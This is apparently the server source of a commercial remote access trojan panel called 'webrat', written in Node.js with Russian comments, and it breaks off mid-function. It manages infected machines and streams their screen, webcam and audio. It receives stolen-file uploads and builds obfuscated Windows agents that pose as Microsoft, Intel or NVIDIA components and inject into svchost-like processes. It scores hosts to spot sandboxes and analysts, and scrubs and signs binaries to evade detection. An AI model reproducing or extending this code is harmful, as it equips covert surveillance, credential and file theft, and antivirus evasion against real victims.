'use strict';
const http = require('node:http');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const crypto = require('node:crypto');
const { execFile } = require('node:child_process');

// .env читаем сами: реальные переменные окружения имеют приоритет
(() => {
  const f = path.join(__dirname, '.env');
  if (!fs.existsSync(f)) return;
  let n = 0;
  for (const line of fs.readFileSync(f, 'utf8').split('\n')) {
    const m = line.match(/^\s*([A-Za-z0-9_]+)\s*=\s*(.*)$/);
    if (!m) continue;
    const v = m[2].trim().replace(/^(['"])(.*)\1$/, '$2');
    if (process.env[m[1]] === undefined) { process.env[m[1]] = v; n++; }
  }
  console.log(`[env] .env загружен, новых ключей: ${n}`);
})();

const db = require('./db');
const auth = require('./auth');
const pages = require('./pages');
const store = require('./store');
const payments = require('./payments');
const da = require('./donationalerts');

const PORT = Number(process.env.PORT) || 3000;
const KEY = process.env.ACTIVATION_KEY || '123';
const PUBLIC_URL = (process.env.PUBLIC_URL || '').trim().replace(/\/+$/, '');
const SIGN_PFX = process.env.SIGN_PFX || '';
const SIGN_PASS = process.env.SIGN_PASS || '';
const SIGN_NAME = process.env.SIGN_NAME || '';
const SIGN_URL = process.env.SIGN_URL || '';
const ROOT = __dirname;
const ONLINE_MS = 15000;
const MAX_BODY = 12 * 1024 * 1024;
const STEAL_MAX = 400 * 1024 * 1024;
const STEAL_PART = 16 * 1024 * 1024;
const PAYLOAD_MAX = 200 * 1024 * 1024;
const PAYLOAD_PART = 8 * 1024 * 1024;
const STEAL_DIR = path.join(os.tmpdir(), 'webrat-steal');
const JOIN_DIR = path.join(os.tmpdir(), 'webrat-join');
const GO_ROOT = path.join(ROOT, 'tools', 'go');
const GO_BIN = path.join(GO_ROOT, 'bin', 'go');
const GO_CACHE = path.join(ROOT, 'tools', 'gocache');
const TOOLS_BIN = path.join(ROOT, 'tools', 'bin');
const RSRC = path.join(TOOLS_BIN, 'rsrc');
const STUB = path.join(TOOLS_BIN, 'stub.exe');
const GARBLE = path.join(TOOLS_BIN, 'garble');
const VERSIONINFO = path.join(TOOLS_BIN, 'goversioninfo');
const MAGIC = Buffer.from('WRBNDR01');
const CRYPT_MAGIC = 'WRCRYPT1';
const FOOTER_LEN = 69;

// куда хеллоуим: берём случайно, чтобы не держать одну сигнатуру
const HOSTS = ['svchost.exe', 'dllhost.exe', 'RuntimeBroker.exe', 'taskhostw.exe', 'sihost.exe'];

// легенда для ресурса версии — тоже рандом, чтобы не прибивать имя
const VERSION_NAMES = [
  ['Microsoft Corporation', 'Microsoft Visual C++ Runtime'],
  ['Microsoft Corporation', 'Windows Driver Foundation'],
  ['Intel Corporation', 'Intel Driver Support'],
  ['Realtek Semiconductor', 'Realtek Audio Console'],
  ['NVIDIA Corporation', 'NVIDIA Container']
];

const CLIENTS = new Map();
const BUILDS = new Map();
const PAYLOADS = new Map();
const GEO = new Map();

// ---- сессии панели: один аккаунт = одно устройство ----
const LIVE = new Map();
const SESSION_TTL = 45000;
const sidOf = (req) => String(req.headers['x-webrat-sid'] || '');

function sessionBusy(userId, sid) {
  const cur = LIVE.get(userId);
  if (!cur) return false;
  if (Date.now() - cur.at > SESSION_TTL) return false;
  return cur.sid !== sid;
}

function bindSession(userId, sid) {
  if (userId && sid) LIVE.set(userId, { sid, at: Date.now() });
}

const CLIENT_FILE = 'clients.json';
const CLIENT_KEEP_MS = 30 * 864e5;
const GHOST_KEEP_MS = 2 * 864e5;
const GHOST_MAX = 60;
const saveClients = store.writer(CLIENT_FILE, 4000);
const saveThumbs = store.writer('thumbs.json', 20000);

const LOG_FILE = 'logs.json';
const LOG_KEEP = 2000;
const saveLogs = store.writer(LOG_FILE, 1500);
const LOGS = store.read(LOG_FILE, []).filter((e) => e && e.at).slice(0, LOG_KEEP);

const SETTINGS = store.read('settings.json', {});
const saveSettings = store.writer('settings.json', 200);
const ghostsHidden = () => SETTINGS.showGhosts !== true;

function logEvent(kind, c, detail = '') {
  LOGS.unshift({
    at: Date.now(), kind,
    id: c?.id || '', host: c?.host || '—', user: c?.user || '—', ip: c?.ip || '—',
    oid: c?.owner || '', owner: db.findById(c?.owner)?.login || '—',
    tag: c?.tag || '', detail: String(detail).slice(0, 300)
  });
  if (LOGS.length > LOG_KEEP) LOGS.length = LOG_KEEP;
  saveLogs(LOGS);
}

let lastKeyErr = 0;

function persistClients() {
  const out = {};
  let n = 0;
  for (const c of CLIENTS.values()) {
    if (++n > 600) break;
    out[c.id] = {
      id: c.id, first: c.first, last: c.last, host: c.host, os: c.os, user: c.user,
      ip: c.ip, tag: c.tag, cc: c.cc || '', owner: c.owner || '', build: c.build,
      ghost: !!c.ghost, ghostWhy: c.ghostWhy || ''
    };
  }
  saveClients(out);
}

function persistThumbs() {
  const out = {};
  let n = 0;
  for (const c of CLIENTS.values()) {
    if (!c.thumb) continue;
    if (++n > 600) break;
    out[c.id] = c.thumb;
  }
  saveThumbs(out);
}

function restoreClients() {
  const saved = store.read(CLIENT_FILE, {});
  const thumbs = store.read('thumbs.json', {});
  const now = Date.now();
  for (const v of Object.values(saved)) {
    if (!v || !v.id) continue;
    if (now - (Number(v.last) || 0) > CLIENT_KEEP_MS) continue;
    CLIENTS.set(String(v.id), {
      id: String(v.id), first: Number(v.first) || now, last: Number(v.last) || 0,
      host: String(v.host || '?'), os: String(v.os || '?'), user: String(v.user || '?'),
      ip: String(v.ip || '—'), tag: String(v.tag || ''), cc: String(v.cc || ''),
      thumb: String(thumbs[v.id] || ''), owner: String(v.owner || ''), build: String(v.build || ''),
      ghost: !!v.ghost, ghostWhy: String(v.ghostWhy || ''), steal: null,
      queue: [], out: new Map(), stream: false, scale: 2, stale: true, offlineLogged: true,
      subs: new Set(), frames: 0, fps: 0,
      camSubs: new Set(), camFrames: 0, camFps: 0, camFrame: null,
      audioSubs: new Set(), audioBack: [], audioSeq: 0, audioBytes: 0
    });
  }
  if (CLIENTS.size) console.log(`[clients] восстановлено с диска: ${CLIENTS.size}`);
}
restoreClients();

// ---- метрики нагрузки ----
const METRICS = [];
const METRIC_KEEP = 150;
const REQ = { n: 0, err: 0 };
const NET = { in: 0, out: 0 };
let loopLag = 0;
let loopPrev = Date.now();
let prevCpu = process.cpuUsage();
let lastSampleAt = Date.now();
let lastReq = 0;
let lastNetIn = 0;
let lastNetOut = 0;

setInterval(() => {
  const now = Date.now();
  const drift = now - loopPrev - 1000;
  loopLag = Math.max(0, drift);
  loopPrev = now;
}, 1000).unref?.();

const byteLen = (c) => (typeof c === 'string' ? Buffer.byteLength(c) : (Buffer.isBuffer(c) ? c.length : 0));
const onlineCount = () => {
  let n = 0;
  const now = Date.now();
  for (const c of CLIENTS.values()) if (now - (c.last || 0) < ONLINE_MS) n++;
  return n;
};
const streamCount = () => {
  let n = 0;
  for (const c of CLIENTS.values()) n += c.subs.size + c.camSubs.size + c.audioSubs.size;
  return n;
};

function sample() {
  const now = Date.now();
  const dt = Math.max(200, now - lastSampleAt);
  const cpu = process.cpuUsage(prevCpu);
  prevCpu = process.cpuUsage();
  const mem = process.memoryUsage();
  const total = os.totalmem();
  const free = os.freemem();
  METRICS.push({
    at: now,
    cpu: +Math.min(100, ((cpu.user + cpu.system) / 1000 / dt) * 100).toFixed(1),
    rss: mem.rss,
    heap: mem.heapUsed,
    sys: total - free,
    sysTotal: total,
    lag: loopLag,
    rps: Math.max(0, Math.round(((REQ.n - lastReq) * 1000) / dt)),
    netIn: Math.max(0, Math.round(((NET.in - lastNetIn) * 1000) / dt)),
    netOut: Math.max(0, Math.round(((NET.out - lastNetOut) * 1000) / dt)),
    clients: CLIENTS.size,
    online: onlineCount(),
    streams: streamCount(),
    builds: BUILDS.size
  });
  if (METRICS.length > METRIC_KEEP) METRICS.shift();
  lastSampleAt = now;
  lastReq = REQ.n;
  lastNetIn = NET.in;
  lastNetOut = NET.out;
}
setInterval(sample, 2000).unref?.();

const TYPES = {
  '.css': 'text/css; charset=utf-8',
  '.js': 'text/javascript; charset=utf-8',
  '.ico': 'image/x-icon',
  '.png': 'image/png',
  '.gif': 'image/gif',
  '.webp': 'image/webp',
  '.jpg': 'image/jpeg',
  '.svg': 'image/svg+xml',
  '.json': 'application/json; charset=utf-8'
};

function getCookie(req, name) {
  for (const part of (req.headers.cookie || '').split(';')) {
    const i = part.indexOf('=');
    if (i > 0 && part.slice(0, i).trim() === name) return decodeURIComponent(part.slice(i + 1));
  }
  return null;
}

const secure = (req) => req.headers['x-forwarded-proto'] === 'https';
const cookieStr = (t, req) => `sid=${t}; HttpOnly; Path=/; SameSite=Lax; Max-Age=86400${secure(req) ? '; Secure' : ''}`;

function publicBase(req) {
  if (PUBLIC_URL) return PUBLIC_URL;
  const proto = String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim()
    || (req.socket.encrypted ? 'https' : 'http');
  const host = String(req.headers['x-forwarded-host'] || req.headers.host || '').split(',')[0].trim();
  return `${proto}://${host}`;
}

function currentUser(req) {
  const s = auth.getSession(getCookie(req, 'sid'));
  return s ? db.findById(s.userId) : null;
}

function html(res, code, body, headers = {}) {
  res.writeHead(code, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store', 'X-Content-Type-Options': 'nosniff', ...headers });
  res.end(body);
}

function json(res, code, obj) {
  res.writeHead(code, { 'Content-Type': 'application/json; charset=utf-8', 'Cache-Control': 'no-store' });
  res.end(JSON.stringify(obj));
}

function redirect(res, to, headers = {}) {
  res.writeHead(303, { Location: to, ...headers });
  res.end();
}

function readRaw(req, limit = MAX_BODY) {
  return new Promise((resolve) => {
    const chunks = [];
    let size = 0;
    let done = false;
    const fin = () => {
      if (done) return;
      done = true;
      resolve(Buffer.concat(chunks));
    };
    req.on('data', (c) => {
      size += c.length;
      if (size > limit) {
        try { req.destroy(); } catch {}
        return fin();
      }
      chunks.push(c);
    });
    req.on('end', fin);
    req.on('close', fin);
  });
}

async function readBody(req, limit) {
  const raw = (await readRaw(req, limit)).toString('utf8');
  try { return JSON.parse(raw); }
  catch { return Object.fromEntries(new URLSearchParams(raw)); }
}

function notFound(res) {
  html(res, 404, '<h1 style="font:500 14px monospace;color:#888">404</h1>');
}

function serveStatic(res, p) {
  const full = path.join(ROOT, path.normalize(p).replace(/^(\.\.[\\/])+/, ''));
  if (!full.startsWith(ROOT)) return notFound(res);
  fs.readFile(full, (err, buf) => {
    if (err) return notFound(res);
    res.writeHead(200, { 'Content-Type': TYPES[path.extname(full)] || 'application/octet-stream', 'Cache-Control': 'no-cache' });
    res.end(buf);
  });
}

const STATIC_EXT = new Set(Object.keys(TYPES));
const clientIp = (req) => String(req.headers['x-forwarded-for'] || '').split(',')[0].trim() || '—';
const safeName = (s) => String(s || '').replace(/[^\w.-]+/g, '_').slice(0, 40);
const fileSafe = (s) => {
  let n = path.basename(String(s || '').trim());
  if (!n || n === '.' || n === '..') n = 'payload.exe';
  n = n.replace(/[\\/:*?"<>|]+/g, '_').replace(/[\x00-\x1f]+/g, '_');
  return n.slice(0, 64);
};
const accentOf = (u) => (/^#[0-9a-f]{6}$/i.test(u?.accent || '') ? u.accent : '#8a8a8a');
const snowOf = (u) => u?.snow !== false;
const stab = (t) => (['sub', 'design', 'pass', 'del', 'sess'].includes(t) ? t : 'sub');

const canSee = (u, c) => !!u && (u.role === 'admin' || (c.owner || '') === u.id);
const ownClients = (u) => [...CLIENTS.values()].filter((c) => canSee(u, c) && !(ghostsHidden() && c.ghost));
const ownLogs = (u) => (u.role === 'admin' ? LOGS : LOGS.filter((e) => e.oid === u.id));

const GEO_EMPTY = { cc: '', hosting: false };

async function geoInfo(ip) {
  if (!ip || ip === '—') return GEO_EMPTY;
  const hit = GEO.get(ip);
  if (hit) return hit;
  let info = GEO_EMPTY;
  try {
    const r = await fetch(`http://ip-api.com/json/${encodeURIComponent(ip)}?fields=countryCode,hosting,proxy`, {
      signal: AbortSignal.timeout(2500)
    });
    const j = await r.json();
    info = { cc: String(j.countryCode || '').toLowerCase().slice(0, 2), hosting: !!j.hosting || !!j.proxy };
  } catch {}
  if (GEO.size > 4000) GEO.clear();
  GEO.set(ip, info);
  return info;
}

const HEX_HOST = /^[0-9a-f]{8,20}$/i;
const SB_HOST = /^(sandbox|wdag|virus|malware|vps|cloud|test|win-|analys)/i;
const GENERIC_USERS = new Set([
  'admin', 'administrator', 'user', 'pc', 'sandbox', 'virus', 'malware',
  'john', 'test', 'wdagutilityaccount', 'analyst', 'sample', 'emily', 'james', 'guest'
]);

function detectGhost(f, info) {
  const why = [];
  const hex = HEX_HOST.test(f.host);
  const sb = !hex && SB_HOST.test(f.host);
  const wdag = String(f.user || '').toLowerCase() === 'wdagutilityaccount';
  const empty = f.apps > 0 && f.apps < 15 && f.procs > 0 && f.procs < 45;

  let score = 0;
  if (hex) { score += 4; why.push('hex-host'); }
  if (sb) { score += 3; why.push('sb-host'); }
  if (empty) { score += 4; why.push('пустой пк: ' + f.apps + ' программ'); }
  if (wdag) { score += 4; why.push('wdag-учётка'); }
  if (GENERIC_USERS.has(String(f.user || '').toLowerCase())) { score += 1; why.push('типовая учётка'); }
  if (f.up > 0 && f.up < 120) { score += 2; why.push('up<2m'); }
  else if (f.up > 0 && f.up < 900) { score += 1; why.push('up<15m'); }
  if (f.procs > 0 && f.procs < 40) { score += 1; why.push('proc<40'); }
  if (f.apps > 0 && f.apps < 40) { score += 1; why.push('apps<40'); }
  if (info.hosting) why.push('hosting-ip');

  const ghost = (hex && score >= 4) || (sb && score >= 4) || empty || wdag || score >= 9;
  return { ghost, score, why: why.join(' ') };
}

function view(c) {
  return {
    id: c.id, host: c.host, os: c.os, user: c.user, ip: c.ip, tag: c.tag, cc: c.cc || '',
    thumb: c.thumb || '',
    owner: db.findById(c.owner)?.login || '—', oid: c.owner || '',
    build: c.build, ghost: c.ghost ? 1 : 0, steal: c.steal?.state === 'ready' ? 1 : 0,
    status: Date.now() - c.last < ONLINE_MS ? 'on' : 'off', last: c.last
  };
}

function queue(id, type, arg, data) {
  const c = CLIENTS.get(id);
  if (!c) return null;
  const cid = crypto.randomBytes(6).toString('hex');
  c.queue.push({ cid, type, arg, data });
  return cid;
}

function waitOut(c, cid, ms = 25000) {
  return new Promise((resolve) => {
    const t0 = Date.now();
    const tick = () => {
      const r = c.out.get(cid);
      if (r) { c.out.delete(cid); return resolve(r); }
      if (Date.now() - t0 > ms) return resolve({ ok: false, data: 'таймаут ответа' });
      setTimeout(tick, 200);
    };
    tick();
  });
}

function writePart(res, buf) {
  try {
    res.write('--wr\r\nContent-Type: image/jpeg\r\nContent-Length: ' + buf.length + '\r\n\r\n');
    res.write(buf);
    res.write('\r\n');
  } catch {}
}

function dropSteal(c) {
  if (c?.steal?.fd != null) {
    try { fs.closeSync(c.steal.fd); } catch {}
  }
  if (c?.steal?.file) {
    try { fs.unlinkSync(c.steal.file); } catch {}
  }
  if (c) c.steal = null;
}

function dropPayload(token) {
  const p = PAYLOADS.get(token);
  if (p?.fd != null) {
    try { fs.closeSync(p.fd); } catch {}
  }
  if (p?.file) {
    try { fs.unlinkSync(p.file); } catch {}
  }
  PAYLOADS.delete(token);
}

function goEnv() {
  return {
    ...process.env,
    GOROOT: GO_ROOT,
    PATH: `${path.join(GO_ROOT, 'bin')}:${TOOLS_BIN}:${process.env.PATH || ''}`,
    GOCACHE: GO_CACHE,
    GOPATH: path.join(ROOT, 'tools', 'gopath'),
    HOME: '/tmp',
    GOTOOLCHAIN: 'local',
    GOOS: 'windows',
    GOARCH: 'amd64',
    CGO_ENABLED: '0',
    GOFLAGS: '-p=1'
  };
}

const exec = (file, args, opts) => new Promise((resolve, reject) => {
  execFile(file, args, opts, (err, stdout, stderr) => {
    if (err) {
      const detail = String(stderr || '').trim() || String(stdout || '').trim() || err.message;
      const hint = err.killed ? ' [процесс убит: таймаут или нехватка памяти]' : '';
      return reject(new Error(detail.slice(0, 1500) + hint));
    }
    resolve(stdout);
  });
});

async function ensureRsrc() {
  if (fs.existsSync(RSRC)) return RSRC;
  await exec(GO_BIN, ['install', 'github.com/akavel/rsrc@latest'], {
    env: { ...goEnv(), GOOS: 'linux', GOARCH: 'amd64', GOBIN: TOOLS_BIN },
    timeout: 240000, maxBuffer: 4 * 1024 * 1024
  });
  return fs.existsSync(RSRC) ? RSRC : null;
}

let vinfoPromise = null;
function ensureVersionInfo() {
  if (fs.existsSync(VERSIONINFO)) return Promise.resolve(VERSIONINFO);
  if (vinfoPromise) return vinfoPromise;
  vinfoPromise = (async () => {
    fs.mkdirSync(TOOLS_BIN, { recursive: true });
    try {
      await exec(GO_BIN, ['install', 'github.com/josephspurrier/goversioninfo/cmd/goversioninfo@latest'], {
        env: { ...goEnv(), GOOS: 'linux', GOARCH: 'amd64', GOBIN: TOOLS_BIN },
        timeout: 240000, maxBuffer: 4 * 1024 * 1024
      });
    } catch (e) {
      console.warn('[res] goversioninfo не установился:', String(e.message || e).slice(0, 200));
    }
    return fs.existsSync(VERSIONINFO) ? VERSIONINFO : null;
  })();
  vinfoPromise.catch(() => { vinfoPromise = null; });
  return vinfoPromise;
}

let garblePromise = null;
function ensureGarble() {
  if (fs.existsSync(GARBLE)) return Promise.resolve(GARBLE);
  if (garblePromise) return garblePromise;
  garblePromise = (async () => {
    fs.mkdirSync(TOOLS_BIN, { recursive: true });
    try {
      await exec(GO_BIN, ['install', 'mvdan.cc/garble@latest'], {
        env: { ...goEnv(), GOOS: 'linux', GOARCH: 'amd64', GOBIN: TOOLS_BIN },
        timeout: 300000, maxBuffer: 8 * 1024 * 1024
      });
    } catch (e) {
      console.warn('[garble] не установился:', String(e.message || e).slice(0, 200));
    }
    return fs.existsSync(GARBLE) ? GARBLE : null;
  })();
  garblePromise.catch(() => { garblePromise = null; });
  return garblePromise;
}

let stubPromise = null;
function ensureStub() {
  let src = 0;
  try { src = fs.statSync(path.join(ROOT, 'binder.go')).mtimeMs; } catch {}
  try {
    if (fs.existsSync(STUB) && fs.statSync(STUB).mtimeMs >= src) return Promise.resolve(STUB);
  } catch {}
  if (stubPromise) return stubPromise;
  stubPromise = (async () => {
    fs.mkdirSync(TOOLS_BIN, { recursive: true });
    const dir = fs.mkdtempSync('/tmp/wr-stub-');
    try {
      fs.copyFileSync(path.join(ROOT, 'binder.go'), path.join(dir, 'binder.go'));
      fs.writeFileSync(path.join(dir, 'go.mod'), 'module stub\n\ngo 1.21\n');
      await exec(GO_BIN, ['build', '-trimpath', '-buildvcs=false', '-ldflags', '-s -w -H windowsgui', '-o', STUB, '.'], {
        cwd: dir, env: goEnv(), timeout: 300000, maxBuffer: 8 * 1024 * 1024
      });
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
    if (!fs.existsSync(STUB)) throw new Error('стаб-склейщик не собрался');
    return STUB;
  })();
  stubPromise.catch(() => { stubPromise = null; });
  return stubPromise;
}

// ---- ресурс: версия + манифест + иконка одним syso, чтобы не было двух .rsrc ----
async function writeResources(dir, { icon, admin, name }) {
  icon = icon || makeIco();

  const manifest = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity type="win32" name="${safeName(name)}.app" version="1.4.0.0"/>
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security>
      <requestedPrivileges>
        <requestedExecutionLevel level="${admin ? 'requireAdministrator' : 'asInvoker'}" uiAccess="false"/>
      </requestedPrivileges>
    </security>
  </trustInfo>
  <application xmlns="urn:schemas-microsoft-com:asm.v3">
    <windowsSettings>
      <dpiAware xmlns="http://schemas.microsoft.com/SMI/2005/WindowsSettings">true/pm</dpiAware>
      <longPathAware xmlns="http://schemas.microsoft.com/SMI/2016/WindowsSettings">true</longPathAware>
    </windowsSettings>
  </application>
  <compatibility xmlns="urn:schemas-microsoft-com:compatibility.v1">
    <application>
      <supportedOS Id="{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}"/>
      <supportedOS Id="{1f676c76-80e1-4239-95bb-83d0f6d0da78}"/>
    </application>
  </compatibility>
</assembly>`;
  fs.writeFileSync(path.join(dir, 'app.manifest'), manifest);
  fs.writeFileSync(path.join(dir, 'icon.ico'), icon);

  const tool = await ensureVersionInfo();
  if (tool) {
    const [company, product] = VERSION_NAMES[Math.floor(Math.random() * VERSION_NAMES.length)];
    const b = Math.floor(Math.random() * 900) + 100;
    const ver = `1.4.0.${b}`;
    const info = {
      FixedFileInfo: {
        FileVersion: { Major: 1, Minor: 4, Patch: 0, Build: b },
        ProductVersion: { Major: 1, Minor: 4, Patch: 0, Build: b },
        FileFlagsMask: '3f', FileFlags: '00', FileOS: '040004', FileType: '01', FileSubType: '00'
      },
      StringFileInfo: {
        CompanyName: company,
        FileDescription: product,
        FileVersion: ver,
        InternalName: safeName(name),
        LegalCopyright: `© ${company}`,
        OriginalFilename: `${safeName(name)}.exe`,
        ProductName: product,
        ProductVersion: ver
      },
      VarFileInfo: { Translation: { LangID: '0409', CharsetID: '04B0' } }
    };
    fs.writeFileSync(path.join(dir, 'versioninfo.json'), JSON.stringify(info, null, 2));
    const args = ['-platform-specific=false', '-manifest', path.join(dir, 'app.manifest'), '-icon', path.join(dir, 'icon.ico')];
    args.push('-o', path.join(dir, 'rsrc.syso'), path.join(dir, 'versioninfo.json'));
    try {
      await exec(tool, args, { cwd: dir, env: goEnv(), timeout: 90000, maxBuffer: 4 * 1024 * 1024 });
      return;
    } catch (e) {
      console.warn('[res] goversioninfo не отработал:', String(e.message || e).slice(0, 200));
    }
  }

  // запасной путь: только иконка, без версии и манифеста
  try {
    const r = await ensureRsrc();
    if (!r) return;
    await exec(r, ['-arch', 'amd64', '-ico', path.join(dir, 'icon.ico'), '-o', path.join(dir, 'rsrc.syso')], {
      cwd: dir, env: goEnv(), timeout: 60000, maxBuffer: 4 * 1024 * 1024
    });
  } catch (e) {
    console.warn('[res] rsrc не отработал:', String(e.message || e).slice(0, 200));
  }
}

// ---- сборка агента: сначала garble, при сбое обычный go ----
async function buildAgent(dir, out, flags, env) {
  const garble = await ensureGarble();
  if (garble) {
    try {
      await exec(garble, [
        '-tiny', '-literals', 'build', '-trimpath', '-buildvcs=false',
        '-tags', 'netgo,osusergo', '-ldflags', flags.join(' '), '-o', out, '.'
      ], { cwd: dir, env, timeout: 480000, maxBuffer: 8 * 1024 * 1024 });
      if (fs.existsSync(out)) return 'garble';
    } catch (e) {
      console.warn('[build] garble упал, собираю обычным go:', String(e.message || e).slice(0, 200));
      try { fs.rmSync(out, { force: true }); } catch {}
    }
  }
  await exec(GO_BIN, [
    'build', '-trimpath', '-buildvcs=false',
    '-gcflags', 'all=-dwarf=false',
    '-tags', 'netgo,osusergo',
    '-ldflags', flags.join(' ') + ' -X runtime.buildVersion=',
    '-o', out, '.'
  ], { cwd: dir, env, timeout: 300000, maxBuffer: 8 * 1024 * 1024 });
  return 'go';
}

// ---- сборка стаба-конверта под конкретный билд ----
async function buildCryptStub(joined, rid, host) {
  const dir = fs.mkdtempSync('/tmp/wr-cstub-');
  try {
    fs.copyFileSync(path.join(ROOT, 'crypt.go'), path.join(dir, 'crypt.go'));
    fs.writeFileSync(path.join(dir, 'go.mod'), 'module crypt\n\ngo 1.21\n');
    const cout = path.join(dir, 'stub.exe');
    await exec(GO_BIN, [
      'build', '-trimpath', '-buildvcs=false',
      '-gcflags', 'all=-dwarf=false',
      '-ldflags', `-s -w -H windowsgui -buildid ${crypto.randomBytes(16).toString('hex')} -X main.joined=${joined} -X main.rid=${rid} -X main.host=${host}`,
      '-o', cout, '.'
    ], { cwd: dir, env: goEnv(), timeout: 300000, maxBuffer: 8 * 1024 * 1024 });
    return fs.readFileSync(cout);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

// запасная иконка, если свою не выбрали: без неё exe выглядит голым стабом
function makeIco() {
  const S = 32;
  const imgSize = 40 + S * S * 4 + (S * S) / 8;
  const head = Buffer.alloc(22);
  head.writeUInt16LE(1, 2);
  head.writeUInt16LE(1, 4);
  head[6] = S;
  head[7] = S;
  head.writeUInt16LE(1, 10);
  head.writeUInt16LE(32, 12);
  head.writeUInt32LE(imgSize, 14);
  head.writeUInt32LE(22, 18);
  const bih = Buffer.alloc(40);
  bih.writeUInt32LE(40, 0);
  bih.writeInt32LE(S, 4);
  bih.writeInt32LE(S * 2, 8);
  bih.writeUInt16LE(1, 12);
  bih.writeUInt16LE(32, 14);
  const px = Buffer.alloc(S * S * 4);
  for (let y = 0; y < S; y++) {
    for (let x = 0; x < S; x++) {
      const i = ((S - 1 - y) * S + x) * 4;
      const edge = x < 2 || y < 2 || x > S - 3 || y > S - 3;
      const core = x > 9 && x < S - 10 && y > 9 && y < S - 10;
      const v = edge ? 0x22 : core ? 0xd8 : 0x8a;
      px[i] = v;
      px[i + 1] = v;
      px[i + 2] = v;
      px[i + 3] = 0xff;
    }
  }
  return Buffer.concat([head, bih, px, Buffer.alloc((S * S) / 8)]);
}

// ---- чистка PE: rich-заголовок, buildinfo, дата, имена секций, случайный хвост ----
function scrubPe(buf, pad = true) {
  try {
    const b = Buffer.from(buf);
    if (b.length < 0x100 || b[0] !== 0x4D || b[1] !== 0x5A) return buf;
    const lf = b.readUInt32LE(0x3C);
    if (lf + 0x100 > b.length || b.readUInt32LE(lf) !== 0x4550) return buf;

    const coff = lf + 4;
    const nsec = b.readUInt16LE(coff + 2);
    const optSize = b.readUInt16LE(coff + 16);

    // дата: случайная в пределах последних двух лет
    b.writeUInt32LE(1750000000 + Math.floor(Math.random() * 50000000), coff + 8);
    // контрольная сумма: обнуляем
    b.writeUInt32LE(0, lf + 88);

    // rich header в нули
    for (let i = 0x80; i < lf; i++) b[i] = 0;

    // имена секций: случайные буквы
    const sec = lf + 24 + optSize;
    const AB = 'abcdefghijklmnopqrstuvwxyz';
    for (let i = 0; i < nsec; i++) {
      const o = sec + i * 40;
      if (o + 8 > b.length) break;
      for (let k = 0; k < 8; k++) b[o + k] = AB.charCodeAt(Math.floor(Math.random() * AB.length));
    }

    // go buildinfo
    const magic = Buffer.from([0xFF, 0x20, 0x47, 0x6F, 0x20, 0x62, 0x75, 0x69, 0x6C, 0x64, 0x69, 0x6E, 0x66, 0x3A]);
    for (let at = b.indexOf(magic); at !== -1; at = b.indexOf(magic, at + 1)) {
      b.fill(0, at, Math.min(b.length, at + 32));
    }

    // хвост: только если после файла нет футера конверта
    return pad ? Buffer.concat([b, crypto.randomBytes(1 + Math.floor(Math.random() * 4096))]) : b;
  } catch {
    return buf;
  }
}

// ---- подпись: один раз пробуем, при сбое больше не тормозим сборку ----
let signOk = null;
async function signExe(file) {
  if (!SIGN_PFX || !fs.existsSync(SIGN_PFX) || signOk === false) return;
  const dst = file + '.signed';
  try {
    const args = ['sign', '-pkcs12', SIGN_PFX, '-pass', SIGN_PASS, '-h', 'sha256', '-t', 'http://timestamp.digicert.com'];
    if (SIGN_NAME) args.push('-n', SIGN_NAME);
    if (SIGN_URL) args.push('-i', SIGN_URL);
    args.push('-in', file, '-out', dst);
    await exec('osslsigncode', args, { timeout: 120000, maxBuffer: 4 * 1024 * 1024 });
    if (!fs.existsSync(dst)) throw new Error('подписанный файл не создался');
    fs.renameSync(dst, file);
    signOk = true;
  } catch (e) {
    signOk = false;
    try { fs.rmSync(dst, { force: true }); } catch {}
    console.warn('[sign] не подписалось:', String(e.message || e).slice(0, 200));
  }
}

if (!fs.existsSync(GO_BIN)) {
  console.warn('go toolchain не найден — устанавливаю в фоне');
  execFile('bash', [path.join(ROOT, 'setup-go.sh')], { cwd: ROOT, env: goEnv() }, (err, stdout, stderr) => {
    if (err) console.error('setup-go failed:', String(stderr || err.message).slice(0, 800));
    else console.log(stdout);
  });
}

setInterval(() => {
  for (const c of CLIENTS.values()) {
    c.fps = c.frames || 0;
    c.frames = 0;
    c.camFps = c.camFrames || 0;
    c.camFrames = 0;
  }
}, 1000).unref?.();

setInterval(() => {
  const now = Date.now();
  let gone = 0;
  const ghosts = [...CLIENTS.values()].filter((c) => c.ghost).sort((a, b) => (b.last || 0) - (a.last || 0));
  for (let i = 0; i < ghosts.length; i++) {
    const g = ghosts[i];
    if (g.subs.size || g.camSubs.size || g.audioSubs.size) continue;
    if (i >= GHOST_MAX || now - (g.last || 0) > GHOST_KEEP_MS) { dropSteal(g); CLIENTS.delete(g.id); gone++; }
  }
  for (const [id, c] of CLIENTS) {
    if (c.subs.size || c.camSubs.size || c.audioSubs.size) continue;
    if (now - c.last > CLIENT_KEEP_MS) { dropSteal(c); CLIENTS.delete(id); gone++; }
    else if (c.steal && c.steal.at && now - c.steal.at > 3600e3) dropSteal(c);
  }
  for (const [k, v] of PAYLOADS) {
    if (now - v.at > 1800e3) dropPayload(k);
  }
  if (gone) { persistClients(); persistThumbs(); }
}, 60000).unref?.();

setInterval(() => {
  const now = Date.now();
  for (const c of CLIENTS.values()) {
    const off = now - (c.last || 0) > ONLINE_MS;
    if (off && !c.offlineLogged) { c.offlineLogged = true; logEvent('offline', c, c.ghost ? 'связь пропала (песочница)' : 'связь пропала'); }
    if (!off && c.offlineLogged) c.offlineLogged = false;
  }
}, 20000).unref?.();

setInterval(() => {
  const now = Date.now();
  for (const [id, s] of LIVE) if (now - s.at > 600000) LIVE.delete(id);
}, 60000).unref?.();

setInterval(() => db.syncPremium(), 60000).unref?.();
setInterval(() => payments.poll(), 15000).unref?.();
db.syncPremium();

for (const c of CLIENTS.values()) c.owner = db.resolveOwner(c.owner);

(function fixOwners() {
  const fallback = db.admins()[0]?.id || '';
  let n = 0;
  for (const c of CLIENTS.values()) {
    if (c.owner && db.findById(c.owner)) continue;
    if (!fallback) break;
    c.owner = fallback;
    n++;
  }
  if (n) { persistClients(); console.log(`[clients] перевешено на админа: ${n}`); }
